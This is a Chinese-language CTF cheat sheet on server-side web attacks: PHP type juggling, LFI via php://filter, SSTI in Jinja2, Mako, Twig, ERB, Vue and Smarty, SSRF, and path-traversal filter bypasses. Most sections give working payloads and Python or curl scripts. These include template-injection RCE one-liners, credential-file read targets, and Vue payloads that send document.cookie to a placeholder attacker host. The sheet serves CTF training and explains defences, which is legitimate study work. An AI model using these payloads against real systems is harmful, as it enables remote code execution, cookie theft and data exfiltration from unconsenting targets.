# CTF Web - 服务端注入攻击

## 目录
- [PHP 类型杂耍](#php-type-juggling)
- [PHP 文件包含 / php://filter](#php-file-inclusion--phpfilter)
- [SQL 注入](#sql-injection) — 已移至 [sql-injection.md](sql-injection.md)
- [Python str.format() 属性遍历（PlaidCTF 2017）](#python-strformat-attribute-traversal-plaidctf-2017)
- [SSTI（服务端模板注入）](#ssti-server-side-template-injection)
  - [Jinja2 RCE](#jinja2-rce)
  - [Go 模板注入](#go-template-injection)
  - [EJS 服务端模板注入](#ejs-server-side-template-injection)
  - [ERB SSTI + Sequel::DATABASES 绕过（BearCatCTF 2026）](#erb-ssti--sequeldatabases-bypass-bearcatctf-2026)
  - [Mako SSTI](#mako-ssti)
  - [Twig SSTI](#twig-ssti)
  - [经由 toString.constructor 的 Vue.js 模板注入（VolgaCTF 2018）](#vuejs-template-injection-via-tostringconstructor-volgactf-2018)
  - [经由 `__dict__.update()` 的 SSTI 引号过滤绕过（ApoorvCTF 2026）](#ssti-quote-filter-bypass-via-__dict__update-apoorvctf-2026)
- [SSRF](#ssrf)
  - [Host 头 SSRF（MireaCTF）](#host-header-ssrf-mireactf)
  - [用于 TOCTOU（检查时刻到使用时刻）的 DNS 重绑定](#dns-rebinding-for-toctou-time-of-check-to-time-of-use)
  - [Curl 重定向链绕过](#curl-redirect-chain-bypass)
  - [未转义点号正则白名单绕过（Meepwn CTF Quals 2018）](#unescaped-dot-regex-allowlist-bypass-meepwn-ctf-quals-2018)
  - [经由 HTTPS 的基于 SNI 的 FTP 协议走私（PlaidCTF 2018）](#sni-based-ftp-protocol-smuggling-via-https-plaidctf-2018)
  - [经由 Host 头的 Apache mod_vhost_alias 文档根目录覆盖（RCTF 2018）](#apache-mod_vhost_alias-docroot-override-via-host-header-rctf-2018)
- [PHP hash_hmac 在数组输入时返回 NULL（AceBear 2018）](#php-hash_hmac-returns-null-with-array-input-acebear-2018)
- [经由 CVE-2017-1000480 注释注入的 Smarty SSTI（Insomni'hack 2018）](#smarty-ssti-via-cve-2017-1000480-comment-injection-insomnihack-2018)
- [递归替换遍历 `....//`（35C3 2018）](#recursive-replace-traversal--35c3-2018)
- [PHP (int) 转换前导数字遍历（35C3 2018）](#php-int-cast-leading-number-traversal-35c3-2018)
- [strpos 子串匹配黑名单绕过（TUCTF 2018）](#strpos-substring-match-blacklist-bypass-tuctf-2018)
- [User-Agent 门控 robots.txt（TAMUctf 2019）](#user-agent-gated-robotstxt-tamuctf-2019)
- [PHP log()/INF 数学相等 + 递归 urldecode()（Pragyan CTF 2019）](#php-loginf-math-equality--recursive-urldecode-pragyan-ctf-2019)

关于 XXE、XML 注入、PHP 可变变量滥用、uniqid/正则绕过、命令注入以及 GraphQL 利用，参见 [server-side-2.md](server-side-2.md)。关于代码执行攻击（Ruby/Perl/JS/LaTeX/Prolog 注入、PHP preg_replace /e、ReDoS、文件上传转 RCE、PHP 反序列化、XPath 注入、Thymeleaf SpEL SSTI），参见 [server-side-exec.md](server-side-exec.md)。关于 SQLi 关键字片段化、SQL WHERE 绕过、经由 DNS 的 SQL、bash 花括号展开、Common Lisp 注入、PHP7 OPcache 等更多内容，参见 [server-side-exec-2.md](server-side-exec-2.md)。关于反序列化攻击（Java、Pickle）与竞争条件，参见 [server-side-deser.md](server-side-deser.md)。关于 CVE 专项利用、路径遍历绕过、Flask/Werkzeug 调试以及其他高级技术，参见 [server-side-advanced.md](server-side-advanced.md)。

---

## PHP 类型杂耍

**模式：** PHP 的松散比较（`==`）会执行隐式类型转换，导致意外的相等结果，从而绕过认证与校验检查。

**比较表（全部为 `true`，使用 `==`）：**
| 比较 | 结果 | 原因 |
|-----------|--------|-----|
| `0 == "php"` | `true` | 非数字字符串转换为 `0` |
| `0 == ""` | `true` | 空字符串转换为 `0` |
| `"0" == false` | `true` | `"0"` 为假值 |
| `NULL == false` | `true` | 均为假值 |
| `NULL == ""` | `true` | 均为假值 |
| `NULL == array()` | `true` | 均为空 |
| `"0e123" == "0e456"` | `true` | 两者都按科学计数法解析为 `0` |

**使用类型杂耍进行认证绕过：**
```php
// Vulnerable: if ($input == $password)
// If $password starts with "0e" followed by digits (MD5 "magic hashes"):
// md5("240610708") = "0e462097431906509019562988736854"
// md5("QNKCDZO")  = "0e830400451993494058024219903391"
// Both compare as 0 == 0 → true
```

**经由 JSON 类型混淆的利用：**
```bash
# Send integer 0 instead of string to bypass strcmp/==
curl -X POST http://target/login \
  -H 'Content-Type: application/json' \
  -d '{"password": 0}'
# PHP: 0 == "any_non_numeric_string" → true
```

**针对 strcmp 的数组绕过：**
```bash
# strcmp(array, string) returns NULL, which == 0 == false
curl http://target/login -d 'password[]=anything'
# PHP: strcmp(["anything"], "secret") → NULL → if(!strcmp(...)) passes
```

**防御：** 使用严格比较（`===`），它会同时检查值和类型。

**关键洞察：** 针对 PHP 比较端点，始终测试 `0`、`""`、`NULL`、`[]` 以及 `"0e..."` 魔法哈希值。JSON `Content-Type` 允许在应用期望字符串的地方发送整数 `0`。

---

## PHP 文件包含 / php://filter

**模式：** PHP `include`、`require`、`require_once` 接受动态路径。配合 `php://filter`，可以在不执行的情况下泄露源代码。

**基础 LFI：**
```php
// Vulnerable: include($_GET['page'] . ".php");
// Exploit: page=../../../../etc/passwd%00  (null byte, PHP < 5.3.4)
// Modern: page=php://filter/convert.base64-encode/resource=index
```

**经由 php://filter 的源代码泄露：**
```bash
# Base64-encode prevents PHP execution, leaks raw source
curl "http://target/?page=php://filter/convert.base64-encode/resource=config"
# Returns: PD9waHAgJHBhc3N3b3JkID0gInMzY3IzdCI7IC...
echo "PD9waHAg..." | base64 -d
# Output: <?php $password = "s3cr3t"; ...
```

**用于 RCE 的过滤链（PHP >= 7）：**
```bash
# Chain convert filters to write arbitrary content
php://filter/convert.iconv.UTF-8.CSISO2022KR|convert.base64-encode|..../resource=php://temp
```

**常见 LFI 目标：**
```text
/etc/passwd                          # User enumeration
/proc/self/environ                   # Environment variables (secrets)
/proc/self/cmdline                   # Process command line
/var/log/apache2/access.log          # Log poisoning vector
/var/www/html/config.php             # Application secrets
php://filter/convert.base64-encode/resource=index  # Source code
```

**关键洞察：** `php://filter/convert.base64-encode/resource=` 是通过 LFI 读取 PHP 源代码最可靠的方式 —— base64 编码会阻止被包含的文件作为 PHP 执行。

---

## SQL 注入

SQL 注入技术已移至专门的文件。所有 SQL 注入技术见 [sql-injection.md](sql-injection.md)。

---

## Python str.format() 属性遍历（PlaidCTF 2017）

**模式：** Python 的 `str.format()` 方法允许对格式参数进行属性/索引遍历。当用户输入到达 `.format(obj)` 时，攻击者可以访问所传入对象的任意属性。

```python
# Leak object attributes via format string
payload = "{0.__class__.__mro__}"
payload = "{0.secret_field}"

# In Flask: endpoint uses new_name.format(player_object)
# Send: {0.pykemon} to leak all pykemon objects

# Access nested attributes
"{0.__class__.__init__.__globals__}"

# Dictionary key access via bracket notation
"{0[secret_key]}"

# Chaining attribute and index access
"{0.__class__.__mro__[1].__subclasses__()}"
```

**常见易受攻击模式：**
```python
# Vulnerable: user input as format string
greeting = user_input.format(current_user)

# Vulnerable: format with request object
message = template_str.format(request)

# Safe alternative: use positional or keyword args only
greeting = "Hello, {name}!".format(name=user_input)
```

**关键洞察：** 与 `%s` 格式化不同，Python `str.format()` 允许点号记法的属性遍历（`{0.attr.subattr}`）和方括号索引（`{0[key]}`），从而把任何带用户输入的 format 调用变成信息泄露。这与 SSTI 不同 —— 它不需要模板引擎，只需要一个格式字符串由用户控制的 `.format()` 调用。寻找那些把用户输入用于模型对象或 request 对象上的 `.format()` 的 Flask/Django 视图。

---

## SSTI（服务端模板注入）

### Jinja2 RCE
```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Without quotes (use bytes):
{{self.__init__.__globals__.__builtins__.__import__(
    self.__init__.__globals__.__builtins__.bytes([0x6f,0x73]).decode()
).popen('cat /flag').read()}}

# Flask/Werkzeug:
{{config.items()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

### Go 模板注入
```go
{{.ReadFile "/flag.txt"}}
```
**注意：** `{{.ReadFile ...}}` 只有在应用暴露了 `ReadFile` 函数（在其 `template.FuncMap` 中，例如 `template.New("x").Funcs(template.FuncMap{"ReadFile": os.ReadFile})`）时才有效 —— Go 的 `text/template` 没有内置的文件读取功能，因此这个 payload 确认的是自定义 `FuncMap` 条目，而非默认模板行为。

### EJS 服务端模板注入
**模式（Checking It Twice）：** 用户输入在错误路径中被传入 `ejs.render()`。
```javascript
<%- global.process.mainModule.require('./db.js').queryDb('SELECT * FROM table').map(row=>row.col1+row.col2).join(" ") %>
```

### ERB SSTI + Sequel::DATABASES 绕过（BearCatCTF 2026）

**模式（Treasure Hunt 5）：** Sinatra（Ruby）应用使用 ERB 模板。ERBSandbox 限制直接访问数据库，但 `Sequel::DATABASES` 全局列表不受限制。

**检测：** Ruby/Sinatra 应用，源码中有 `require 'erb'`。Cookie 或参数被反射到渲染的响应中。

```bash
# Confirm SSTI
curl --cookie 'name=<%= 7*7 %>' http://target/upload-highscore
# Response contains "49"

# Enumerate tables
curl --cookie 'name=<%= Sequel::DATABASES.first.tables %>' ...
# → [:players]

# Dump schema
curl --cookie 'name=<%= Sequel::DATABASES.first.schema(:players) %>' ...

# Exfiltrate data
curl --cookie 'name=<%= Sequel::DATABASES.first[:players].all %>' ...
```

**关键洞察：** 即使 ERB 沙箱封禁了 `DB` 或 `DATABASE` 常量，`Sequel::DATABASES` 仍是一个列出所有已打开 Sequel 连接的全局数组。它绕过了基于变量名的限制。在 Sinatra 中，cookie 或参数里的 `<%= ... %>` 标签若经由 ERB 模板反射，是常见的 SSTI 载体。

### Mako SSTI

```python
# Detection
${7*7}  # Returns 49

# RCE
<%
  import os
  os.popen("id").read()
%>

# One-liner
${__import__('os').popen('cat /flag.txt').read()}
```

**关键洞察：** Mako 模板（Python）在 `${}` 或 `<% %>` 块内直接执行 Python 代码 —— 没有沙箱，也不需要类遍历。检测方式与 Jinja2 相同（`${7*7}`），但 payload 是纯 Python。

### Twig SSTI

```twig
{# Detection #}
{{7*7}}   {# Returns 49 #}
{{7*'7'}} {# Returns 7777777 (string repeat = Twig, not Jinja2) #}

{# File read #}
{{'/etc/passwd'|file_excerpt(1,30)}}

{# RCE (Twig 1.x) #}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

{# RCE (Twig 3.x via filter) #}
{{['id']|map('system')|join}}
{{['cat /flag.txt']|map('passthru')|join}}
```

**关键洞察：** 通过 `{{7*'7'}}` 区分 Twig 与 Jinja2 —— Twig 会重复字符串（`7777777`），Jinja2 返回 `49`。Twig 3.x 移除了 `_self.env` 访问；改用 `|map('system')` 过滤链。

### 经由 toString.constructor 的 Vue.js 模板注入（VolgaCTF 2018）

**模式：** 利用构造器链执行 JavaScript 的 Vue.js 客户端模板注入。当用户输入在 Vue.js 模板内被渲染（经由 `v-html`、服务端插值写入 Vue 模板，或反射进 `{{ }}` 分隔符）时，模板表达式求值器会执行 JavaScript。

**基础 payload：**
```javascript
// Constructor chaining to create and execute a Function object
${toString.constructor('document.location="http://attacker/?"+document.cookie')()}

// Alternative constructor chain
{{constructor.constructor('return fetch("http://attacker/?c="+document.cookie)')()}}

// Using the _c (createElement) internal to confirm Vue context
{{_c.constructor('return 1')()}}
```

**针对不同 Vue 版本的 payload 变体：**
```javascript
// Vue 2.x — template expressions have access to the component scope
{{constructor.constructor('return this')().document.location='http://attacker/?c='+document.cookie}}

// Vue 2.x — via toString
${toString.constructor('alert(document.domain)')()}

// Vue 3.x — stricter sandbox, but constructor chaining still works
{{(_=toString.constructor('return document'))().cookie}}
```

**检测与利用：**
```python
import requests

target = "http://target/page"

# Step 1: Detect Vue.js template injection
probes = [
    "{{7*7}}",           # Returns 49 if expressions evaluated
    "{{toString()}}",    # Returns [object Object] or similar
    "${7*7}",            # Template literal syntax (some Vue configs)
]
for probe in probes:
    r = requests.get(target, params={"name": probe})
    print(f"Probe: {probe} -> {r.text[:200]}")

# Step 2: Execute via constructor chain
payload = "${toString.constructor('document.location=\"http://attacker/?c=\"+document.cookie')()}"
r = requests.get(target, params={"name": payload})
```

**关键洞察：** Vue.js 模板表达式会求值 JavaScript。当用户输入在 Vue 模板中被渲染时，`toString.constructor(code)()` 会创建并执行一个 Function 对象，从而绕过简单的关键字过滤器。其原理在于 JavaScript 中任意对象上的 `constructor` 属性都提供了对 `Function` 构造器的访问。Vue 2.x 较为宽松；Vue 3.x 有更严格的表达式沙箱，但构造器链通常仍然有效。寻找那些引入了 Vue.js 且使用 `{{ }}` 或 `v-bind` 指令的页面中的反射输入。

### 经由 `__dict__.update()` 的 SSTI 引号过滤绕过（ApoorvCTF 2026）

**模式（KameHame-Hack）：** Jinja2 SSTI 中引号被过滤，从而阻止字符串参数。使用 Python 关键字参数绕过 —— `__dict__.update(key=value)` 无需引号。

```python
# Quotes filtered → can't do {{ config['SECRET_KEY'] }} or string args
# But keyword arguments don't need quotes:
{{player.__dict__.update(power_level=9999999) or player.name}}
```

**工作原理：**
1. `player.__dict__.update(power_level=9999999)` — 通过关键字参数直接修改对象属性（无需引号）
2. `or player.name` — `dict.update()` 返回 `None`（假值），因此 Jinja2 会渲染 `player.name` 作为输出
3. 属性更改在同一会话的多个请求之间持久保留

**关键洞察：** 当 SSTI 过滤器阻止引号/字符串时，Python 的关键字参数语法（`func(key=value)`）无需任何字符串定界符即可工作。`__dict__.update()` 可以修改任意对象属性以绕过应用逻辑（例如游戏状态、认证检查、权限级别）。

### 经由 CVE-2017-1000480 注释注入的 Smarty SSTI（Insomni'hack 2018）

**模式：** Smarty 3 < 3.1.32 在自定义模板资源下，会把模板源文件路径放入编译后模板的 PHP 注释（`/* ... */`）内。如果路径由用户控制且 `*/` 未被净化，注入 `*/phpcode();/*` 就能跳出注释并执行任意 PHP。

```text
# Vulnerable URL pattern — template ID/path is user-controlled:
http://target/?id=*/echo file_get_contents('/flag');/*

# What happens server-side in the compiled template:
# <?php /* source: /path/to/*/echo file_get_contents('/flag');/* */ ?>
# The injected */ closes the comment, PHP code executes, /* reopens a comment
```

```php
// Smarty compiled template (simplified):
// Before injection:
<?php /* Smarty version x, compiled from "user_template_name" */ ?>

// After injection with id = */echo file_get_contents('/flag');/*
<?php /* Smarty version x, compiled from "*/echo file_get_contents('/flag');/*" */ ?>
// Breaks down to:
//   /* Smarty version x, compiled from "*/   ← comment ends here
//   echo file_get_contents('/flag');          ← PHP executes
//   /*" */                                    ← new comment
```

```python
import requests

# Basic file read
r = requests.get("http://target/", params={
    "id": "*/echo file_get_contents('/flag');/*"
})
print(r.text)

# RCE
r = requests.get("http://target/", params={
    "id": "*/system('id');/*"
})
print(r.text)

# If parentheses are filtered, use backtick execution:
r = requests.get("http://target/", params={
    "id": "*/echo `cat /flag`;/*"
})
```

**关键洞察：** Smarty 会把模板源路径放进 `/* ... */` PHP 注释中。如果路径由用户控制且 `*/` 未被净化，就会执行任意 PHP。这影响的是自定义 Smarty 资源（模板名来自用户输入），而非默认基于文件的资源处理器。已在 Smarty 3.1.32 中修复。寻找模板标识符源自 URL 参数的 Smarty 模板渲染场景。

---

## PHP hash_hmac 在数组输入时返回 NULL（AceBear 2018）

**模式：** PHP 的 `hash_hmac()` 返回 `NULL`（伴随警告，而非致命错误），当 `$data` 参数是数组而非字符串时。通过 POST 发送 `nonce[]=x` 会强制该参数成为数组，使 HMAC 输出可预测，因为 `hash_hmac('sha256', NULL, $secret)` 等价于 `hash_hmac('sha256', '', $secret)` —— 但更关键的是，当 `$key` 参数接收到 `NULL`（来自先前出错的 `hash_hmac`）时，所有后续 HMAC 计算都会使用空密钥。

```php
// Vulnerable server code:
$nonce = $_POST['nonce'];
$secret = file_get_contents('/secret_key');
$mac = hash_hmac('sha256', $nonce, $secret);  // returns NULL if $nonce is array

// Later: server uses $mac (NULL) as key for another HMAC
$token = hash_hmac('sha256', 'gimmeflag', $mac);
// hash_hmac('sha256', 'gimmeflag', NULL) == hash_hmac('sha256', 'gimmeflag', '')
// This is a known constant the attacker can precompute!
```

```python
import hmac
import hashlib
import requests

# Precompute the token that the server will generate when mac=NULL
# hash_hmac('sha256', 'gimmeflag', NULL) in PHP == HMAC with empty key in Python
known_token = hmac.new(b'', b'gimmeflag', hashlib.sha256).hexdigest()
print(f"Predicted token: {known_token}")

# Force nonce to be an array, breaking hash_hmac
r = requests.post("http://target/getflag", data={
    "nonce[]": "x",          # PHP receives $_POST['nonce'] as array ['x']
    "token": known_token      # server-side comparison succeeds
})
print(r.text)
```

```text
# HTTP request showing the array injection:
POST /getflag HTTP/1.1
Content-Type: application/x-www-form-urlencoded

nonce[]=x&token=<precomputed_hmac>
```

**关键洞察：** PHP 会静默强制转换类型，`hash_hmac` 在 `$data` 参数非字符串时返回 `NULL`/`false` 而不是抛出错误。始终检查参数是否可以通过 `param[]=value` 强制为数组。该模式也适用于其他 PHP 哈希函数：`md5(array())` 返回 `NULL`，`sha1(array())` 返回 `NULL`。任何把哈希输出作为后续操作密钥串联起来的认证流程，只要中间某个哈希能被强制为 `NULL`，就存在漏洞。

---

## SSRF

### Host 头 SSRF（MireaCTF）

服务端代码使用 HTTP `Host` 头构造内部校验请求：
```go
// Vulnerable: uses client-controlled Host header for internal request
response, err := http.Get("http://" + c.Request.Host + "/validate")
```

**利用：**
1. 搭建由攻击者控制的服务器，返回期望的响应：
   ```python
   from flask import Flask
   app = Flask(__name__)

   @app.route("/validate")
   def validate():
       return '{"access": true}'

   app.run(host='0.0.0.0', port=5000)
   ```
2. 通过 ngrok 或公网 VPS 暴露它，然后携带伪造的 Host 头发送请求：
   ```bash
   curl -H "Host: attacker.ngrok-free.app" https://target/api/secret-object
   ```

**关键洞察：** 服务器发起的是对 `http://<Host-header>/validate` 的内部 HTTP 请求，而不是 `http://localhost/validate`。把 Host 头设为攻击者控制的域名后，校验请求就会发往攻击者的服务器，后者返回 `{"access": true}`。这完全绕过了基于 IP 的访问控制。

**检测：** 服务端代码为内部服务调用而从 `request.Host`、`request.headers['Host']`、`c.Request.Host`（Go/Gin）或 `$_SERVER['HTTP_HOST']`（PHP）构造 URL。

---

### 用于 TOCTOU（检查时刻到使用时刻）的 DNS 重绑定
```python
rebind_url = "http://7f000001.external_ip.rbndr.us:5001/flag"
requests.post(f"{TARGET}/register", json={"url": rebind_url})
requests.post(f"{TARGET}/trigger", json={"webhook_id": webhook_id})
```

### Curl 重定向链绕过
超过 `CURLOPT_MAXREDIRS` 之后，某些实现会再发起一次未经校验的请求：
```c
case CURLE_TOO_MANY_REDIRECTS:
    curl_easy_getinfo(curl, CURLINFO_REDIRECT_URL, &redirect_url);
    curl_easy_setopt(curl, CURLOPT_URL, redirect_url);  // NO VALIDATION
    curl_easy_perform(curl);
```

### 未转义点号正则白名单绕过（Meepwn CTF Quals 2018）

**模式：** SSRF 目标白名单用类似 `/^https?:\/\/meepwntube\.0x1337\.space$/` 的正则实施。作者忘了转义点号，因此 `.` 匹配任意字符。注册一个字面名称包含对应字符的域名（`meepwntubex0x1337.space`），并将其 A 记录指向 `127.0.0.1`。

**利用：**
```bash
# Register meepwntubex0x1337.space, set A record → 127.0.0.1
curl "https://target/fetch?url=http://meepwntubex0x1337.space/internal"
# Regex: /meepwntube.0x1337.space$/ matches (each '.' matched as '.' OR 'x')
# DNS resolves to 127.0.0.1 → SSRF to internal services
```

**关键洞察：** 在 URL 白名单正则中始终转义 `.`（`\.`）并锚定两端（`^...$`）。未转义的点号会把白名单变成通配的前缀/后缀匹配 —— 任何符合骨架的攻击者控制域名都能通过。再配合指向回环/内网地址段的 DNS 记录即可直接 SSRF。

**参考：** Meepwn CTF Quals 2018 — writeup 10441

### 经由 HTTPS 的基于 SNI 的 FTP 协议走私（PlaidCTF 2018）

**模式（idIoT: Camera）：** 一个自定义 FTP 服务器暴露了被动模式握手所用的 `IP` 命令。攻击者唯一的原语是一次浏览器 fetch（XSS）。浏览器拒绝发送自定义 FTP 命令，但会建立 HTTPS 连接 —— 而 TLS ClientHello 以明文包含服务器名称指示（SNI）。该 FTP 服务器忽略未知命令，并把 `\n` 与 `\x00` 都视为命令终止符，因此精心选择的主机名会把 FTP 命令泄露进其解析器。

**利用：**
```text
# Victim SNI hostname encodes the FTP command. The SNI length field
# (2 bytes: 0x00 0x69) becomes 'i\n' when the first byte lines up with ASCII 'i'.
# Subsequent payload bytes carry 'IP 240.1.2.3\n' terminators.

https://ip8.8.8.8.aaaaaa...aaa.127.0.0.1.xip.io:1212/
```
1. 主机 `ip8.8.8.8....xip.io` 解析到 FTP 服务器端口。
2. 浏览器发送 TLS ClientHello，其 SNI 字节内嵌 `IP 240.1.2.3\n`。
3. FTP 服务器的行解析器把这些 SNI 字节看作一条新的 `IP` 命令，将被动模式的目标重设为攻击者。
4. 后续的 `PASV` 响应会把受害者客户端指向攻击者的 IP，从而泄露上传的图片。

**关键洞察：** 原本加密协议中的任何明文成帧（SNI、HTTP Host 头、ALPN）对于解析原始字节的服务器而言都是走私面。当受害者浏览器拒绝直接说目标协议时，选择一种握手会回显攻击者可控字节的协议，并调整主机名，使这些字节恰好构成目标解析器中的有效命令。

**参考：** PlaidCTF 2018 — writeup 10018

### 经由 Host 头的 Apache mod_vhost_alias 文档根目录覆盖（RCTF 2018）

**模式：** 服务器使用 Apache 的 `mod_vhost_alias` 并配置通配文档根目录（如 `VirtualDocumentRoot /var/www/%0/`），因此所服务的目录在请求时根据 `Host` 头推导。PHP 沙箱把执行限制在 `/var/www/sandbox/<token>/` 内，但由于文档根目录本身取自请求头，设置 `Host: ../../var/www/`（或任何相邻虚拟主机）就会在 PHP 检查 `open_basedir` 之前把运行时指向沙箱之外。

**利用：**
```http
GET /shell.php HTTP/1.1
Host: ../admin
```
Apache 将文档根目录解析为 `/var/www/admin`，于是请求落在一个从未打算提供攻击者代码的目录里，从而完全绕过沙箱。

**关键洞察：** 当多租户 Apache 配置从用户可控输入（`Host`、`X-Forwarded-Host`、cookie）计算文档根目录时，下游每一个基于目录的隔离机制（PHP `open_basedir`、chroot 辅助工具）都依赖于这些输入在文档根目录解析*之前*已被净化。要么通过 `ServerName`/`ServerAlias` 固定文档根目录，要么在 Apache 层拒绝包含 `..`、`/` 或 NUL 的 Host 值。

**参考：** RCTF 2018 — writeup 10150

## 递归替换遍历 `....//`（35C3 2018）

**模式：** 过滤器剥离 `../`，只使用单次 `str_replace('../', '', $path)` 处理。payload `....//` 中间恰好包含一次 `../` —— 移除后，周围字符会收缩拼回 `../`。

```text
Accept-Language: ....//....//....//....//flag
            →    ../ ../ ../ ../flag
```

**关键洞察：** 只移除一次子串的非递归过滤器，其残留部分会以重新拼出目标串的方式交错排列。`....//` 用于 `../`；`....\\\\` 用于 `..\`。反复使用直到过滤器迭代到不动点。

**参考：** 35C3 CTF 2018 — flags, writeup 12831

---

## PHP (int) 转换前导数字遍历（35C3 2018）

**模式：** 校验把参数转换为 `(int)` 并与黑名单比较，但原始字符串随后被拼接到文件系统路径中。`(int) "-4133353959107185265/../../admin"` 返回 `-4133353959107185265`，因此数字检查通过，而原始值仍带着路径遍历。

```text
id=-4133353959107185265/../../admin
```

**关键洞察：** 任何*转换*而非*解析*的校验器只能看到前导数字前缀。当同一个字符串在下游被复用时，始终用严格正则（`^-?\d+$`）比较原始输入。

**参考：** 35C3 CTF 2018 — Not(e) accessible, writeup 12879

---

## strpos 子串匹配黑名单绕过（TUCTF 2018）

**模式：** PHP 用 `if (strpos($file, '/etc/passwd') == true) die();` 拦截 LFI 目标。`strpos` 返回子串的*位置*（或 `false`），因此过滤器只会拦截包含该字面字符串的路径。任何指向不同文件的遍历都能通过检查。

```php
# Bypass: file=../../TheEgg.html — strpos returns false, include proceeds
```

另外：`strpos(...) == true`（松散比较）对任何非零偏移都为真；该缺陷的微妙版本会拦截偏移 `>=1` 处的子串匹配，但允许偏移 `0` 处的子串匹配。

**关键洞察：** `strpos()`、`str_contains()` 和 `preg_match()` 是识别检查，不是校验。为文件名/路径安全起见，应使用 `realpath()` 解析完整路径，并与白名单根目录比较。

**参考：** TUCTF 2018 — Easter Egg: Crystal Gate, writeup 12380

---

## User-Agent 门控 robots.txt（TAMUctf 2019）

**模式：** `/robots.txt` 根据 `User-Agent` 提供不同的响应体。人类（默认 UA）看到诱饵文件；`Googlebot/2.1` 等爬虫 UA 则看到真正的 `Disallow:` 列表 —— 挑战正是把路径藏在那里。

```bash
# Decoy
curl -s http://target/robots.txt
# "WHAT IS UP, MY FELLOW HUMAN! ..."

# Real file
curl -s -A 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' \
     http://target/robots.txt
# User-agent: Googlebot
# Disallow: /super-secret-admin-panel/
# Disallow: /flag-is-here.txt
```

当侦察发现带主题的 robots.txt 诱饵时，始终轮换常见爬虫 UA：

```bash
for UA in \
  'Googlebot/2.1' \
  'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)' \
  'Mozilla/5.0 (compatible; YandexBot/3.0)' \
  'facebookexternalhit/1.1' \
  'Slackbot-LinkExpanding 1.0' \
  'Twitterbot/1.0'; do
  echo "=== $UA ==="
  curl -s -A "$UA" http://target/robots.txt
done
```

**关键洞察：** 对 `robots.txt`（以及 `sitemap.xml`、`/.well-known/*`、首页）按 bot 区分的的内容协商，可能泄露通常对人类浏览器隐藏的路径。始终测试 `User-Agent: Googlebot/2.1` 及其他主要爬虫签名 —— 同样的绕过也适用于允许 bot 抓取索引内容的付费墙，以及仅凭 UA 把爬虫加入白名单的 WAF。

**参考：** TAMUctf 2019 — Robots Rule, writeup 13707

---

## PHP log()/INF 数学相等 + 递归 urldecode()（Pragyan CTF 2019）

**模式 1 — INF == INF：** PHP 对超大浮点数调用 `log()`/`log10()` 返回 `INF`，而 `INF == INF` 为真。类似这样的门控
```php
$a = hash('sha256', $a);              // 64 hex chars, e.g. "a..." -> string
$a = (log10($a ** 0.5)) ** 2;         // "a..." ** 0.5 -> INF, log10(INF) -> INF, **2 -> INF
if ($c > 0 && $d > 0 && $d > $c && $a == $c*$c + $d*$d) { /* pass */ }
```
只要 `$c*$c + $d*$d` 也为 INF 就能通过。`7e1000`（超出 `DBL_MAX`）在 PHP 中是 `INF`，因此 `val3=1&val4=7E1000` 可以满足 `$d > $c` 的排序要求，同时两边都是 INF。

**模式 2 — 递归 urldecode 循环：** 循环要求 `$b != urldecode($b)` 成立十次，且最终值等于 `"WoAHh!"`。`%25` 解码为 `%`，因此每轮都会剥掉一层：把第一个字符编码九次。
```
WoAHh! -> %57oAHh! -> %2557oAHh! -> ... (10 layers) -> %2525252525252525252557oAHh!
```

```bash
curl 'http://target/?val1=a&val2=1&val3=1&val4=7E1000&val5=a&val6=%2525252525252525252557oAHh!'
```

**关键洞察：** PHP 浮点比较接受 `INF == INF`；只要能把两边都推到 `DBL_MAX` 之外，任何数学风格的相等检查都会变得微不足道。被字符串化为浮点数的哈希会坍缩为 0 或 INF，因此 `sha256(x) ** 0.5` 和 `log*()` 是经典的“杂耍”原语。对于递归解码循环，重复 urldecode 的不动点是“不再有 `%`”；用一个字符编码 N 次并加 `%25` 填充，可强制恰好 N 轮。

**参考：** Pragyan CTF 2019 — Mandatory PHP, writeup 13837

---

关于 XXE、XML 注入、命令注入、GraphQL 以及其余 PHP 专属技巧（可变变量、uniqid、顺序正则绕过），参见 [server-side-2.md](server-side-2.md)。
